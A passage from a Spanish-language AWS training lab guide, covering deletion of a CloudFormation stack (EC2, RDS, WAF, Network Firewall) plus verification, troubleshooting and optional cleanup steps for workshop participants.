5. La eliminación de la pila solo afecta los recursos desplegados por ella: ALB, instancia EC2, base de datos RDS, WAF WebACL, AWS Network Firewall, Grupos de seguridad (Security Groups), rol IAM y tablas de rutas de Ingress Routing. La infraestructura de red preexistente (VPC, subredes, Internet Gateway, NAT Gateway) **NO** será afectada por la eliminación, ya que estos recursos son compartidos entre todos los participantes y no fueron creados por la pila

⏱️ **Nota**: La eliminación de la pila puede tardar entre 10 y 15 minutos. Algunos recursos, como la base de datos RDS y el Network Firewall, requieren tiempo adicional para su terminación.

**Mientras espera**, puede:
- Revisar la pestaña **Eventos** de la pila para observar el progreso de la eliminación de cada recurso
- Confirmar que los recursos van desapareciendo de las consolas de EC2, RDS, WAF y VPC

⚠️ Si la eliminación de la pila falla (estado `DELETE_FAILED`), es posible que no se hayan revertido correctamente los cambios manuales del laboratorio o que existan dependencias externas. Notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

## Verificación Final

**✓ Verificación Final**: Confirme que la limpieza se completó exitosamente:

- En la consola de CloudFormation, en el panel de navegación de la izquierda, haga clic en **Pilas**. Confirme que la pila `cfn-infra-segura-{nombre-participante}` muestra el estado **DELETE_COMPLETE** (puede ser necesario activar el filtro de pilas eliminadas para verla) o que ya no aparece en la lista de pilas activas
- Verifique que los siguientes recursos con su sufijo `{nombre-participante}` han sido eliminados:
  - En la consola de EC2: la instancia `ec2-webinstance-{nombre-participante}` ya no aparece o está en estado **Terminada**
  - En la consola de RDS: la base de datos `rds-lab12-{nombre-participante}` ya no aparece
  - En la consola de WAF: el WebACL `waf-webacl-{nombre-participante}` ya no aparece
  - En la consola de VPC (Network Firewall): el firewall `anfw-lab12-{nombre-participante}` ya no aparece

⚠️ Si alguno de los recursos con su sufijo `{nombre-participante}` sigue presente después de que la pila alcance el estado `DELETE_COMPLETE`, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

## Solución de Problemas

Si encuentra dificultades durante este laboratorio, consulte la [Guía de Solución de Problemas](../TROUBLESHOOTING.md) que contiene soluciones a errores comunes.

**Errores que requieren asistencia del instructor:**
- Errores de permisos IAM
- Errores de límites de cuota de AWS

## Limpieza del Día

Para instrucciones opcionales de limpieza al finalizar el día, consulte la [Guía de Limpieza del Día](../limpieza/README.md).

> **Nota**: La limpieza del día es opcional y solo debe realizarse si no continuará con laboratorios posteriores que dependan de los recursos desplegados.
